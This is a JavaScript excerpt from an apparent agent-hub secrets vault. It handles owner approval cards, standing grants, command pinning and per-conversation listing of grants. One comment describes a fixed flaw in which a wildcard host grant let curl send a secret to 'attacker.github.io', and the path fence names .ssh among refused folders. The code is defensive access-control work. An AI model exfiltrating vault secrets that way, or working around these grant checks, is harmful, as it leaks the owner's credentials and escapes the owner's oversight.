    const aw = q.plan.sig == null ? null : byCommand ? { commands: [q.command], until: null, source: 'card' } : { hosts: q.hosts, until: q.plan.ms == null ? null : at0 + q.plan.ms, tool: q.tool, source: 'card' };
    const ms = ms0 !== undefined ? ms0 : byCommand ? null : q.plan.ms == null ? null : q.plan.ms;
    const list = aList0 || (aw ? changesOf(q.conv, q.entries, aw) : []);
    const wUntil = q.window ? at0 + VUG.WINDOW_MS : null;
    const wList = q.window ? wList0 || changesOf(q.conv, q.entries, { window: wUntil, source: 'card' }) : [];
    const lines = changeLines(list, ms, { many: q.plan.many }).map(fill);   // r8 (MINOR 3): the window's words ride facts.window only
    const detail = [fill({ key: REDRAWN_LINE, params: { time: new Date(at0).toISOString() } }), ...q.plan.head, ...lines, ...q.plan.tail].join('\n');
    if (detail.length > DETAIL_MAX) { settle(q, 'changed', 'item-changed'); return { ok: false, code: 'ask_changed' }; }
    const facts = q.facts ? JSON.parse(JSON.stringify(q.facts)) : null;   // the producer's own facts (q keeps them whole for the next redraw; the store bounds what it files)
    if (facts && facts.always) {
      const cf = changeFactsOf(list, ms, { many: q.plan.many });
      const at = q.command && !q.always ? facts.always.command : facts.always;
      if (at && typeof at === 'object') { if (cf.length) at.changes = cf; else delete at.changes; }
    }
    if (facts && q.window) { const tb0 = facts.window && facts.window.turnBy; facts.window = windowFactsOf(wList, wUntil, q.entries, { switchOn: !!q.plan.wswitch }); if (tb0) facts.window.turnBy = tb0; }   // r7; r8: + the switch; B-d868: a redraw keeps who started the turn (the ask's fact, never re-read)
    if (facts) facts.redrawn = { at: at0 };
    let stored = detail;
    if (q.todoId && userTodos) {
      let st = null;
      try { st = typeof userTodos.redrawItem === 'function' ? userTodos.redrawItem((it) => it.id === q.todoId && !!it.action && it.action.type === ACTION_TYPE && it.action.askId === q.askId, { detail, facts }) : null; } catch { st = null; }
      if (!st || !st.ok) { settle(q, 'changed', 'item-changed'); return { ok: false, code: 'ask_changed' }; }
      stored = String(st.detail || '');
    }
    q.detail = stored; q.facts = facts; q.plan.sig = q.plan.sig == null ? null : changeSigOf(list); q.plan.wsig = q.window ? changeSigOf(wList) : null;
    log(`${convWord(q)}: the run card for \`${q.head}\` was drawn again — what its ${aList0 ? '«Always»' : wList0 ? '«Allow for 1 hour»' : 'answer'} writes changed since it was shown`);
    return { ok: false, code: 'ask_redrawn' };
  }
  /** r4 (B): a standing request's card re-drawn in place the same way (its lines, its i18n lines, its facts). */
  function redrawRequest(q, list) {
    q.changes = list; q.redrawnAt = now();   // r5: marked as drawn again (its first line, `facts.redrawn`)
    const lines = standingWords(q);
    const detail = lines.map(fill).join('\n');
    if (detail.length > DETAIL_MAX) { settleRequest(q, 'changed', 'item-changed'); return { ok: false, code: 'ask_changed' }; }
    const facts = standingFactsOf(q);
    let stored = detail;
    if (q.todoId && userTodos) {
      let st = null;
      try {
        const cur = typeof userTodos.get === 'function' ? userTodos.get(q.todoId) : null;
        st = typeof userTodos.redrawItem === 'function' ? userTodos.redrawItem((it) => it.id === q.todoId && !!it.action && it.action.type === REQUEST_TYPE && it.action.askId === q.askId, { detail, facts, i18n: { ...((cur && cur.i18n) || {}), detail: lines } }) : null;   // r5: through the store's OWN bounds
      } catch { st = null; }
      if (!st || !st.ok) { settleRequest(q, 'changed', 'item-changed'); return { ok: false, code: 'ask_changed' }; }
      stored = String(st.detail || '');
    }
    q.detail = stored; q.changeSig = changeSigOf(list);
    log(`${convWord(q)}: the standing request card for ${q.ref} was drawn again — what its Allow writes changed since it was shown`);
    return { ok: false, code: 'ask_redrawn' };
  }
  const STANDING_SWITCH_LINE = 'Allow also turns on «Usable by agent runs» for this entry — it opens it for THIS conversation; any grants you paused stay paused.';
  const hostWord = (h, tool) => (String(h).startsWith('*.') && tool ? `${h} (via ${tool})` : h);
  const standingWords = (r) => [
    ...(r.redrawnAt ? [{ key: REDRAWN_LINE, params: { time: new Date(r.redrawnAt).toISOString() } }] : []),   // r5: a card drawn again says so first
    { key: 'Secret: {label} — {ref}', params: { label: r.label, ref: r.ref } },
    ...noteLine(r),   // lane vault-entry-description
    { key: 'What for, in the agent\'s words: {purpose}', params: { purpose: r.purpose } },
    ...(r.hosts.length ? [{ key: 'For commands to {hosts} — the hosts a command may connect to.', params: { hosts: r.hosts.map((h) => hostWord(h, r.tool)).join(', ') } }] : []),
    ...(r.command ? [{ key: 'For the command {command} — VibeSpace cannot see where it sends the secret; Allow means you trust this command itself. A changed program or script asks again.', params: { command: r.commandWords } }, { key: 'It runs: {program} {arg}', params: { program: [r.command.program, ...(r.command.pre || [])].join(' '), arg: r.command.arg == null ? '' : r.command.arg } }] : []),   // the real paths on their own line (a path the card links never runs into a sentence)
    ...changeLines(r.changes || [], null),   // r4 (B): a scope of its own this Allow REPLACES (held with an end, or ended) — said, and compared again at the press
    ...(r.switchOn ? [{ key: STANDING_SWITCH_LINE }] : []),   // r2 (MINOR 5): the Allow flips a closed entry's switch — the card says so, as the run card's «Always» does
    { key: 'Until you revoke it — the same as «Who may use it…» on its row in ⚙ System ▸ Vault…, which lists it and takes it back. A lock does not end it (nothing runs while it is locked). Allow asks for the second password.' },
  ];
  /** r2 (VISUAL — 主开发's read of vsr-1 / vsr-5: the standing card was PROSE, the raw vault:// ref in its key line and half
   *  linkified on the phone): THE CARD'S FACTS — what foryou-actions standingCardOf draws as the run card's label rows (密钥 =
   *  the entry's NAME, 用途, 主机 or 命令, 运行 = the program) + ONE 技术细节 fold (the reference as code, the paths, how it ends).
   *  `detail` stays the prose for an older client (and THE BELT's exact text). */
  const standingFactsOf = (r) => ({
    v: 1, kind: 'standing', who: r.who, secret: r.label, purpose: r.purpose, ref: r.ref,
    hosts: r.hosts.map((h) => ({ host: h, ...(String(h).startsWith('*.') && r.tool ? { tool: r.tool } : {}) })),
    command: r.command ? { words: r.commandWords, program: r.command.program, pre: (r.command.pre || []).slice(), script: r.command.arg } : null,
    switchOn: !!r.switchOn, changes: changeFactsOf(r.changes || [], null),   // r4 (B): one per scope this Allow replaces
    ...(r.redrawnAt ? { redrawn: { at: r.redrawnAt } } : {}),   // r5: the card's mark (foryou-actions REDRAWN_WORDS)
  });
  /** r2 (MAJOR 2): why a --command is not pinned, in words the agent can act on (VR.pinOf's `why`). */
  const pinWords = (name, p) => (p.why === 'inline' ? `«${p.word}» carries inline code or names a module — inline code / module runs cannot be pinned to a shape: write the code to a file and run that (--command "${name} <that file>")`
    : p.why === 'option' ? `«${p.word}» is an option ${name}'s pin grammar does not name (it may run other code first) — ask for the command without it (--command "${name} <script>"), or for the hosts it connects to (--host)`
    : p.why === 'no-script' ? `no script file is named — code ${name} reads from stdin cannot be pinned to a shape; name the script (--command "${name} <script>")`
    : p.why === 'not-a-script' ? `«${p.word}» is not a script file ${name} runs (${(p.ext || []).join(' ')}) — the hub pins only a script it can read by its bytes`
    : p.why === 'specifier' ? `«${p.word}» names a module by a URI scheme (npm:, jsr:, file:, data:, http: …) — ${name} resolves it itself and never reads a file of that name; save the code as a file and name its path (--command "${name} ./<file>")`
    : p.why === 'path-search' ? `«${p.word}» has no '/' — ${name} may look a bare name up on PATH when the folder has none, so it is not the file the hub reads; name its path (--command "${name} ./${p.word}")`
    : p.why === 'no-grammar' ? `${name} cannot be pinned to a shape: ${p.words} — ask for the hosts its commands connect to (--host) instead`
    : `${name} is outside the shell and interpreter tables — VibeSpace cannot tell whether it runs code its arguments name (a launcher, a build tool); run a script through its interpreter, or ask for the hosts it connects to (--host)`);
  async function requestStanding({ caller, scope, ref, row, said, hosts, command, tool, cwd }) {
    if (!useGrants) return named('failed');
    if (hosts != null && (!Array.isArray(hosts) || hosts.length > GM.HOSTS_MAX || hosts.some((h) => typeof h !== 'string'))) return named('standing_bad_host');
    const hl = (hosts || []).map((h) => h.trim()).filter(Boolean);
    const gh = hl.length ? GM.hostListOf(hl) : [];
    if (gh === null) return named('standing_bad_host');
    // r2 (MAJOR 1 — the acceptance: `--host '*.github.io'` with no tool covered the domain for EVERY program, curl to
    // attacker.github.io ran by grant, and the stored row broke the owner's own Save): a WILDCARD host is scoped to the CLI that
    // uses it — the request names it (`--tool`, a tool whose destination the hub reads), or it is refused by name with the recipe
    let tl = null;
    if (tool != null && String(tool).trim()) {
      tl = VR.toolNameOf(String(tool).trim());
      if (!/^[a-z0-9][a-z0-9.+-]{0,39}$/.test(tl) || !VR.knownToolOf(tl)) return named('standing_bad_tool', { tool: String(tool).slice(0, 40) });
    }
    const wild = gh.filter((h) => String(h).startsWith('*.'));
    if (wild.length && !tl) return named('tool_required', { ref: ref.ref, host: wild[0], words: `${MORE_WORDS.tool_required}: vibespace-vault request ${ref.ref} --standing --host ${gh.join(',')} --tool <the CLI you run, e.g. curl> --for "<what it is for>"` });
    let token = null, typed = null;
    if (command != null && String(command).trim()) {
      const words = String(command).length > 600 ? null : splitCommand(String(command).trim());
      if (!words || !words.length || words.length > 24 || words.some((w) => !w)) return named('command_unreadable');
      const place = fenced(String(cwd || caller.cwd || ''), caller.cwd, caller.checkout);
      if (!place) return named('cwd_refused');
      const resolved = resolveTool(words[0], place, agentEnv());
      if (!resolved) return VR.refusedTool(words[0]) || named('tool_not_found', { tool: VR.toolNameOf(words[0]) });
      const refusedT = VR.refusedTool(words[0], { resolved });
      if (refusedT) return refusedT;   // a tool the run door refuses is refused here by the same name
      const name = VR.toolNameOf(words[0], resolved), kind = VR.toolKindOf(name);
      if (kind === 'tool' && VR.knownToolOf(name)) return named('command_has_hosts');   // its destination is read from the command — a hosts grant
      // r2 (MAJOR 2): THE PIN GRAMMAR (VR.pinOf — the run door's own commandCandidateOf reads it): only a script file after the
      // options the interpreter's row names; inline code, a module, an unknown option, stdin, a program outside the tables ⇒ by name
      const pin = kind !== 'tool' ? VR.pinOf(name, words) : { ok: false, why: 'program' };
      if (!pin.ok) return named('command_not_pinnable', { why: pin.why, words: pinWords(name, pin) });
      token = await commandTokenOf({ program: resolved, pre: pin.pre, arg: pin.arg, file: true, kind }, place, { programWritable: !(isRootOwned(resolved) && isRootOwned(path.dirname(resolved))) });   // the run door's own programWritable rule — the same token a run reads
      if (!token) return named('command_unreadable');
      typed = words.slice(0, pin.at + 1).map(argWord).join(' ');   // the words it pins (the script's own arguments after it are free)
      if (vaultState() !== 'unlocked') return named('vault_locked');   // re-read after the read
    }
    if (!gh.length && !token) return named('scope_required');
    const who = String(VB.actorName(caller.name, 'a conversation')).slice(0, 80);
    const principal = holderOf(drawnFor(caller.conversationId, who));
    const grant = { hosts: gh, commands: token ? [token] : null, until: null, tool: tl, source: 'request' };   // r3/r3b: it replaces a member with an end — never widens it
    // r2 (MAJOR 1): THE OWNER'S ROW RULES — the ONE validator setRow / addMember read (useGrants.judgeMember) judges the row this
    // Allow would write BEFORE the card is filed: a row the owner could not save is never asked for, never written
    const judged = useGrants.judgeMember(ref.id, principal, grant);
    if (!judged.ok) return { ...judged, ref: ref.ref };
    const scopeKey = JSON.stringify([gh.slice().sort(), tl, token ? GM.commandKeyOf(token) : null]);
    const quietPair = pairOf(scope, ref.id);   // r2 (MINOR 6): a Deny quiets the (conversation, entry) pair for EVERY ask kind and scope
    const pair = `${quietPair}\nstanding\n${scopeKey}`;
    // already held: a USABLE member of this conversation covers every named host (a wildcard by the same tool) and the command —
    // nothing to ask; r2 (below the cut): a member WITH AN END is `timed` + its end, never `standing`
    try {
      const d0 = load();
      const h = heldOf(caller).find((x) => x.id === ref.id);
      const covers = h && gh.every((x) => (h.hosts || []).includes(x) && (!String(x).startsWith('*.') || ((h.toolFor || {})[x] || null) === tl)) && (!token || (h.commands || []).some((c) => GM.commandKeyOf(c) === GM.commandKeyOf(token)));
      const ends = covers ? [...gh.map((x) => (h.scopes || []).find((s) => s.kind === 'host' && s.host === x)), ...(token ? [(h.scopes || []).find((s) => s.kind === 'command' && s.key === GM.commandKeyOf(token))] : [])].filter(Boolean).map((s) => s.until).filter((u) => u != null) : [];   // r4: the asked scopes' OWN ends
      if (covers && d0 && memberUsable(d0, ref.id, h.grant)) return ends.length ? { ok: true, already: 'timed', ref: ref.ref, grant: h.grant, until: new Date(Math.min(...ends)).toISOString() } : { ok: true, already: 'standing', ref: ref.ref, grant: h.grant };
    } catch { /* unreadable: ask */ }
    const up = reqByPair.get(pair);
    if (up && requests.has(up)) return named('request_pending', { ref: ref.ref });
    const qu = reqQuiet.get(quietPair);
    if (qu && qu > now()) return named('request_quiet', { ref: ref.ref, until: new Date(qu).toISOString() });
    const askers = new Set([...requests.values()].map((x) => x.scope));
    if ([...requests.values()].filter((x) => x.scope === scope).length >= REQUESTS_PER_CALLER) return named('too_many_requests');
    if (askers.size >= REQUEST_CALLERS_MAX && !askers.has(scope)) return named('too_many_askers');   // the same two caps as a plain request (B-4934: callers, never requests)
    const askId = randomBytes(16).toString('hex');
    const d1 = load();
    const q = { askId, pair, quietPair, scope, conv: caller.conversationId, sessionKey: caller.sessionKey || null, who, ref: ref.ref, id: ref.id, label: String(row.label || ref.label).slice(0, 120), note: noteOfRow(row), purpose: said, detail: '', askedAt: now(), todoId: null, standing: true, hosts: gh, tool: tl, command: token, commandWords: typed,
      changes: changesOf(caller.conversationId, [ref.id], grant), switchOn: !(d1 && !d1.refused && d1.runnable.has(ref.id)) };
    q.changeSig = changeSigOf(q.changes);   // r4 (B): what the card said it writes — the press compares the words of then with these
    const lines = standingWords(q);
    q.detail = lines.map(fill).join('\n');
    if (q.detail.length > DETAIL_MAX) return named('card_too_long');
    if (userTodos) {
      try {
        const it = userTodos.add(caller.sessionKey || 'vault', {
          origin: 'vault', urgency: 'high', kind: 'action', by: 'agent', sessionName: who,   // NO expiresAt: it waits for the owner (a lock withdraws it)
          text: `${who} asks for a standing grant on a stored secret`,
          detail: q.detail,
          i18n: { text: { key: '{who} asks for a standing grant on a stored secret', params: { who } }, detail: lines },
          action: { type: 'vault-grant-ask', askId, standing: true },   // = REQUEST_TYPE; `standing`: its answers are Allow (standing) / Deny
          facts: standingFactsOf(q),   // r2: the card's label rows + its 技术细节 fold (foryou-actions standingCardOf)
        });
        q.todoId = it && it.id;
      } catch (e) {
        log(`${caller.conversationId || caller.sessionKey || 'a conversation'}: the standing request could not be filed in For you: ${e.message}`);
        return named('ask_unfiled');
      }
    }
    requests.set(askId, q); reqByPair.set(pair, askId);
    askingLine();
    audit('vault-request', { by: { kind: 'agent', key: caller.sessionKey || null, name: caller.name || null }, conv: scope, entry: ref.ref, purpose: said, askId, standing: true, ...(gh.length ? { hosts: gh } : {}), ...(tl ? { tool: tl } : {}), ...(typed ? { command: typed } : {}) });
    return { ok: true, askId, ref: ref.ref, todoId: q.todoId || null, standing: true, ...(gh.length ? { hosts: gh } : {}), ...(tl ? { tool: tl } : {}), ...(typed ? { command: typed } : {}) };
  }
  /** A PERSON's answer to a request (src/routes/vault.js: people only): once | 8h | deny → the grant row. A grant opens a
   *  closed entry for a conversation — the per-row switch's job — so it needs the switch's 验证是你 (`reauthed`: this page's
   *  window, the second password again; the review: a click alone is a header a local process can forge on a hub with no
   *  sign-in); Deny stays a click. */
  function answerRequest(askId, { answer: a, reauthed = false, by = 'user', person = false, to = null } = {}) {   // `to` (row B-5418): as `answer`'s
    const id = String(askId || '');
    const q = requests.get(id);
    if (!q) return { ok: false, code: settled.has(id) ? 'ask_settled' : 'ask_unknown' };
    if (q.saving) return named('ask_saving');   // B-574d: its Allow is on its way to the disk; it ends by that, or can be answered again
    if (!GRANT_ANSWERS.includes(a)) return { ok: false, code: 'bad_grant_answer' };
    if (a !== 'deny' && !!q.standing !== (a === 'standing')) return { ok: false, code: 'bad_grant_answer' };   // lane vault-standing-request: a standing request is answered Allow (standing) / Deny; a plain one once / 8h / Deny
    const runsNow = askerRuns(q), said = { by: String(by).slice(0, 40), conv: q.scope, entry: q.ref, askId: q.askId };   // row B-0b2c: the asker, by its window and its id of now, before anything is written of it
    const mark = () => (person ? { decidedBy: 'person', decidedAt: now() } : null);   // r4: the person verdict's mark (the route's `person`)
    if (a === 'deny') { settleRequest(q, 'denied', 'answered', mark()); audit('vault-grant', { ...said, answer: 'deny' }); return { ok: true, outcome: 'denied' }; }
    if (vaultState() !== 'unlocked') { settleRequest(q, 'vault_locked'); return { ok: false, code: 'vault_locked' }; }
    if (!reauthed) return { ok: false, code: 'reveal_needs_password' };   // the card stays up
    // THE BELT (as the run card's): a grant is for what the owner was SHOWN — the item still open, this request's, its very detail
    if (q.todoId && userTodos && typeof userTodos.get === 'function') {
      let it = null; try { it = userTodos.get(q.todoId); } catch { }
      const shown = !!(it && it.status === 'open' && it.action && it.action.type === REQUEST_TYPE && it.action.askId === q.askId && String(it.detail || '') === q.detail);
      if (!shown) { settleRequest(q, 'changed', 'item-changed'); return { ok: false, code: 'ask_changed' }; }
    }
    if (!runsNow) { settleRequest(q, 'denied', 'gone'); return { ok: false, code: 'conversation_gone' }; }
    const ref = VR.parseRef(q.ref), row = ref && rowOf(ref);
    if (!row) { settleRequest(q, 'denied', 'entry gone'); return { ok: false, code: 'entry_unknown' }; }
    if (!classOf(ref, row).runnable) { settleRequest(q, 'denied', 'its own door'); return { ok: false, code: 'entry_has_its_own_door' }; }
    if (q.standing) {
      // lane vault-standing-request: THE OWNER'S ROW — the very vault-use member «谁可以用…» writes (this conversation × the hosts /
      // the command shape, no end, source 'request'), the switch opened in the same act (a press: only this member resumed)
      const grant = { hosts: q.hosts, commands: q.command ? [q.command] : null, until: null, tool: q.tool || null, source: 'request' };   // r2: a wildcard carries its tool (the row rules judged it before the card)
      // r4 (B — the acceptance P2: a standing card filed while nothing was held, a 30-day «Always» landed, the Allow then dropped
      // it unnamed): THE CARD SAYS WHAT THE ROW WILL BE, AT THE PRESS — the change this very write makes NOW against the words
      // the card was drawn with; another ⇒ nothing is written, the card is drawn again with the words of now
      const whom = whomOf(q.conv, q.who, to); if (!whom.ok) return whom;
      const nowChanges = changesOf(q.conv, [q.id], grant, whom);
      if (changeSigOf(nowChanges) !== q.changeSig) return redrawRequest(q, nowChanges);
      const so = TRAIL.saying({ ask: q.todoId, how: 'card' }, () => standOpen([q.id], holderOf(whom), grant, said.by, () => requests.get(q.askId) === q));
      if (!so.ok && so.judged) { settleRequest(q, 'denied', so.why); return so.judged; }
      { const h = heldIn(so); if (h) return h; }   // 主开发 r3147 (2): held, by code or cause ⇒ the request stays open to press again after the lift (the agent is never told «denied»)
      if (!so.ok) { settleRequest(q, 'denied', so.code); return { ok: false, code: so.code, ...(so.failed ? { failed: so.failed } : {}) }; }
      const pk = GM.principalKey(GM.bareOf(whom.to)), end = () => {
      try { alwaysTakenBack(String(q.id), 'revoked', pk); } catch { }   // (r1834's third read) a standing Allow may move a card's end on its hosts: that card says «replaced»
      audit('vault-grant', { ...said, answer: 'standing', grants: so.grants, ...(q.hosts.length ? { hosts: q.hosts } : {}), ...(q.commandWords ? { command: q.commandWords } : {}), changes: auditChangesOf(so.changes) });   // r4 (D): what the write added, replaced and ended — the write's own result, never the card's guess
      endInFlight(q.scope, q.id);
      if (endedGrants.delete(q.quietPair)) endsSave();   // B-a14b: a standing approval of the pair — the old end is no longer the news; r13 should: keyed as the record is, the SCOPE × the entry (q.quietPair = pairOf(scope, id)) — q.conv is the conversation's own id, which a fork's scope is not
      settleRequest(q, 'granted', 'answered', fact);
      return { ok: true, outcome: 'granted', grantedFor: 'standing', grant: so.grants[0] || null };
      };
      const fact = { ...(mark() || {}), grantedFor: 'standing', until: null };
      if (!so.landed) return end();
      // B-574d (主开发 r17816): no run waits behind it, so the card stays till the right is on the disk. A lock meanwhile leaves it (the Allow came first); closed by somebody else meanwhile, the later act stands and the right is taken back
      q.saving = true;
      savingOn(q, REQUEST_TYPE, { as: 'granted', fact: { ...fact, ...so.claim } });
      return so.landed.then((r) => {
        q.saving = false;
        if (r === 'closed' || requests.get(q.askId) !== q) return named('ask_settled');
        if (r === 'kept') return end();
        if (vaultState() !== 'unlocked') { settleRequest(q, 'vault_locked', 'locked'); return named('vault_locked'); }
        savingOn(q, REQUEST_TYPE, null);
        return named('not_written', { words: GS.NOT_SAVED.given, grantHalf: 'given' });
      });
    }
    const t = now(), until = t + GRANT_MS;
    const prev = grants.get(q.pair);
    if (prev) grantEnded(prev, 'replaced', t);
    const g = { conv: q.scope, key: null, entries: [q.id], until, once: a === 'once', at: t, by: said.by, askId: q.askId, purpose: q.purpose, todoId: q.todoId || null };
    grants.set(q.pair, g);
    endInFlight(q.scope, q.id);
    if (endedGrants.delete(q.pair)) endsSave();   // B-a14b: a new approval of the pair — the old end is no longer the news
    armGrantEnd(q.pair, g);
    audit('vault-grant', { ...said, answer: a, until });
    // r4: the item says which of its verbs. r6 (主开发: «an answer never carries a value an old reader cannot name»): the
    // record stays `granted` — what every reader knows (r5's `granted-8h` read RAW in an old tray) — its facts ADDITIVE
    // (`grantedFor` 'once' | '8h', `until`: the new reader says the duration, an old one «allowed»); the answer's `outcome`
    // stays the one the production client toasts (`granted-once` / `granted`) + the same `grantedFor`
    const grantedFor = a === 'once' ? 'once' : '8h';
    // B-a14b's remainder (r1482): the record keeps WHOSE approval of WHICH entry it is (the conversation, the entry, when, its
    // purpose — the words the request already showed, never a value): a restart ends the grant (memory), and the start writes
    // that end for this conversation × entry from here, so the agent is told how its approval ended
    settleRequest(q, 'granted', 'answered', { ...(mark() || {}), grantedFor, until, conv: q.scope, entry: q.id, at: t, purpose: String(q.purpose || '').slice(0, 400) });
    return { ok: true, outcome: a === 'once' ? 'granted-once' : 'granted', grantedFor, until };
  }
  /** lane vault-paste-request: THE PASTE IS THE GRANT — the owner pasted a NEW free entry into For you in answer to THIS
   *  conversation's request (its purpose on the card, src/server/vault-paste-door.js): the conversation may use that one
   *  entry in runs for GRANT_MS (a lock ends it; each new command shape still draws its run card). No 验证是你: the entry did
   *  not exist before the paste — a press forged on a hub with no sign-in grants only the value it supplied itself, never a
   *  secret the owner had stored. → { ok, until, hours } | a named refusal. */
  function grantPasted({ scope = '', ref = '', purpose = '', hosts = [], by = 'user', requestId = null, todoId = null } = {}) {
    const r = VR.parseRef(String(ref || ''));
    if (!scope || !r || !(VR.isFreeEntry(r.store, r.entry, r.field) || VR.isKeyFile(r.store, r.entry, r.field))) return named('bad_reference');   // lane lg-vault-file: a FILE the owner chose on an agent's card opens the same 8-hour grant
    if (vaultState() !== 'unlocked') return named('vault_locked');
    const t = now(), until = t + GRANT_MS;
    const gh = [...new Set((Array.isArray(hosts) ? hosts : []).map((h) => VR.normHost(h)).filter(Boolean))].slice(0, 64);   // round 7 (MINOR): the grant carries the HOSTS the request named (normalized the same way the reader normalizes a run's destinations) — it admits a run with no card only toward them (a run elsewhere draws its card; no hosts ⇒ every command cards)
    grants.set(pairOf(String(scope), r.id), { conv: String(scope), key: null, entries: [r.id], until, once: false, hosts: gh, at: t, by: String(by).slice(0, 40), askId: null, purpose: String(purpose || '').slice(0, PURPOSE_MAX), todoId: todoId ? String(todoId).slice(0, 80) : null });   // B-a14b's last remainder (r1823): + its paste request's record — a lock, an OFF, a delete or its time end it there too
    audit('vault-grant', { by: String(by).slice(0, 40), conv: String(scope), entry: r.ref, answer: 'pasted', hosts: gh, requestId, until });
    return { ok: true, until, hours: GRANT_MS / 3600e3, hosts: gh, id: r.id, at: t };   // (r1823) + the grant's own id and time: its paste record keeps them
  }
  /** lane vault-standing-request: the standing (vault-use) grants THIS caller holds, as `uses` / `list` say them. */
  // r3205 (2): the entries whose standing row is UNDECIDED (the vault-use marks were damaged) and names this conversation as stored
  const UNDECIDED_WORDS = 'the vault-use marks of these approvals were damaged — they wait for the user, who decides each by saving «Who may use it» again; a run asks its card meanwhile, and asking for them again changes nothing';
  function undecidedOf(caller) {
    if (!useGrants || typeof useGrants.undecidedFor !== 'function' || !caller || !caller.conversationId) return [];
    try {
      const uf = useFacts(caller) || {};
      const refOfId = (id) => { const r = VI.parseRef(id); const x = r && VR.refFor(r.store, r.entry, r.field); return x ? x.ref : null; };
      return useGrants.undecidedFor({ ...uf, conversationKeys: [...new Set([caller.conversationId, ...(uf.conversationKeys || [])].filter(Boolean).map(String))] }).map((h) => refOfId(h.id)).filter(Boolean);
    } catch (e) { log(`the standing approvals waiting for the user could not be listed (${(e && e.message) || e}) — none is said`); return []; }   // r3275 (6): the agent's road is never silent
  }
  function standingOf(caller) {
    if (!useGrants || !caller || !caller.conversationId) return [];
    try {
      const d = load();
      const refOfId = (id) => { const r = VI.parseRef(id); const x = r && VR.refFor(r.store, r.entry, r.field); return x ? x.ref : null; };
      return heldOf(caller)
        .map((h) => ({ entry: refOfId(h.id), grant: h.grant, hosts: h.hosts || [], commands: (h.commands || []).map((c) => VUG.commandWords(c)), scopes: scopesWordsOf(h.scopes), source: h.source || null, since: h.at ? new Date(h.at).toISOString() : null, until: h.until ? new Date(h.until).toISOString() : null, paused: !(d && memberUsable(d, h.id, h.grant)) }))
        .filter((x) => x.entry);
    } catch { return []; }
  }
  /** `vibespace-vault uses` (design D4): THIS conversation's grants, its open requests and its own use lines (the engine reads
   *  the audit file's tail) — references, purposes, times, outcomes, receipts; never a value, never another conversation's. */
  function usesFor(caller = {}) {
    if (caller.job) return named('job_no_use');
    caller = itself(caller);
    const scope = scopeOf(caller);
    if (!scope) return named('unauthorized');
    askersRun([...requests.values()]);   // row B-0b2c: its open requests, also those it filed under another id or in another window
    const t = now(), mine = [];
    for (const [p, g] of grants) { if (!(g.until > t)) { grants.delete(p); grantEnded(g, 'time'); continue; } if (g.conv === scope) mine.push(g); }
    const dOn = load(), onNowOf = (id) => !!(dOn && !dOn.refused && dOn.runnable.has(id));   // B-a14b: switched ON now
    // B-a14b (主开发 r542): USABLE NOW BY THIS CONVERSATION — the entry ON and, when a PRESS opened it, THIS conversation's member
    // resumed (memberUsable: the list's and the judge's one fact); a member the press did not resume is paused — its end is the news
    const heldHere = new Map();
    if (useGrants && caller.conversationId) { try { for (const h of heldOf(caller) || []) if (h && h.id) heldHere.set(h.id, h.grant); } catch { } }
    const usableHere = (id) => onNowOf(id) && !(pressOpened(dOn, id) && heldHere.has(id) && !memberUsable(dOn, id, heldHere.get(id)));
    const refOfId = (id) => { const r = VI.parseRef(id); const x = r && VR.refFor(r.store, r.entry, r.field); return x ? x.ref : null; };
    const wordsOfId = (id) => { const r = VI.parseRef(id), row = r && rowOf(r); if (!row) return {}; const ew = wordsOfRow(row); return { name: ew.name, ...(ew.note ? { note: ew.note } : {}) }; };   // lane vault-entry-description
    return {
      ok: true,
      state: vaultState(),
      grants: mine.map((g) => ({ entry: refOfId(g.entries[0]), ...wordsOfId(g.entries[0]), purpose: g.purpose, once: g.once, until: new Date(g.until).toISOString(), at: new Date(g.at).toISOString() })),
      requests: [...requests.values()].filter((q) => q.scope === scope).map((q) => ({ entry: q.ref, purpose: q.purpose, at: new Date(q.askedAt).toISOString(), ...(q.standing ? { standing: true, hosts: q.hosts, ...(q.commandWords ? { command: q.commandWords } : {}) } : {}) })),
      standing: standingOf(caller),   // lane vault-standing-request: the STANDING grants this conversation holds — «standing · <scope> · since <when>»
      ...(() => { let w = null; try { w = useGrants && typeof useGrants.marksUnread === 'function' ? useGrants.marksUnread() : null; } catch { w = null; } return w ? { standingUnread: w } : {}; })(),   // r3205 (1): the uses verb says the hold as the list verb does — never «none» from a held list
      ...(() => { const u = undecidedOf(caller); return u.length ? { standingUndecided: { entries: u, words: UNDECIDED_WORDS } } : {}; })(),   // r3205 (2)
      // B-a14b: the approvals of this conversation that ENDED in the last 24 h — newest first — so an agent never reads a gone
      // approval as a bug: how it ended, when, and the request that asks again
      ended: [...endedGrants.values()].filter((e) => e.conv === scope && t - e.endedAt <= ENDED_MS && !mine.some((g) => g.entries.includes(e.id)) && !usableHere(e.id) && !(dOn && dOn.suspended && dOn.suspended.has(e.id) && offSinceOf(dOn, e.id) >= e.grantAt)).sort((a, b) => b.endedAt - a.endedAt)   // (an entry THIS conversation can use now — ON, and its member resumed where a press opened it — is never «ask again»; B-a14b)
        .map((e) => ({ entry: refOfId(e.id), ...wordsOfId(e.id), endedBy: e.endedBy, endedAt: new Date(e.endedAt).toISOString(), once: e.once, purpose: e.purpose })),
      ...(() => { const u = typeof vault.usesOf === 'function' ? vault.usesOf(scope) : []; return u && u.unread ? { uses: u, usesUnread: u.unread } : { uses: u }; })(),   // r8661 (3): «not read» said, never «no uses»
      // r3104 (a): a lookup of the ended list while the ends are HELD says so (never a list read as whole); a TORN lift says what was lost and where
      ...(endsHold.held() ? { endedUnread: `${endsHold.words()} — until then the list of approvals that ended may miss one that ended before this start` } : {}),
      ...(endsLost && t - endsLost.at <= ENDED_MS ? { endedLost: `the list of approvals that ended (data/vault-grant-ends.json) was damaged and started empty — its damaged bytes are kept beside it as ${endsLost.name} (not a copy to restore); an approval that ended before then is not listed: ask again (vibespace-vault request <entry>) if you still need one` } : {}),
    };
  }

  // ── THE PLACE: the cwd fence, argv[0] on the base PATH, a template's text ──
  const BV = () => require('../browser-verbs.js');
  const physOps = { lstat: (x) => fs.lstatSync(x), readlink: (x) => fs.readlinkSync(x) }, readText = (x) => fs.readFileSync(x, 'utf8');
  const spell = (d) => { let x = null; try { x = fs.realpathSync(d); } catch { x = null; } return x && x !== d ? [d, x] : [d]; };
  /** `p` (absolute, physical) inside the conversation's project folder / the temp folder / ~/Downloads, outside what the
   *  browser CLI's write rule refuses (.ssh, .git, VibeSpace's data, a home's dot-entries) — → the physical path | null. `checkout`: the one its program works in, by the hub's record; a terminal's program tells of
   *  none, so there the folder it stands in (`stands`: the run's) says which, and opens a true checkout of the folder's own repository only (checkoutBeside) */
  function fenced(p, sessionCwd, checkout = null, stands = p) {
    if (typeof p !== 'string' || p[0] !== '/' || DOOR.blocked(p)) return null;
    const b = BV();
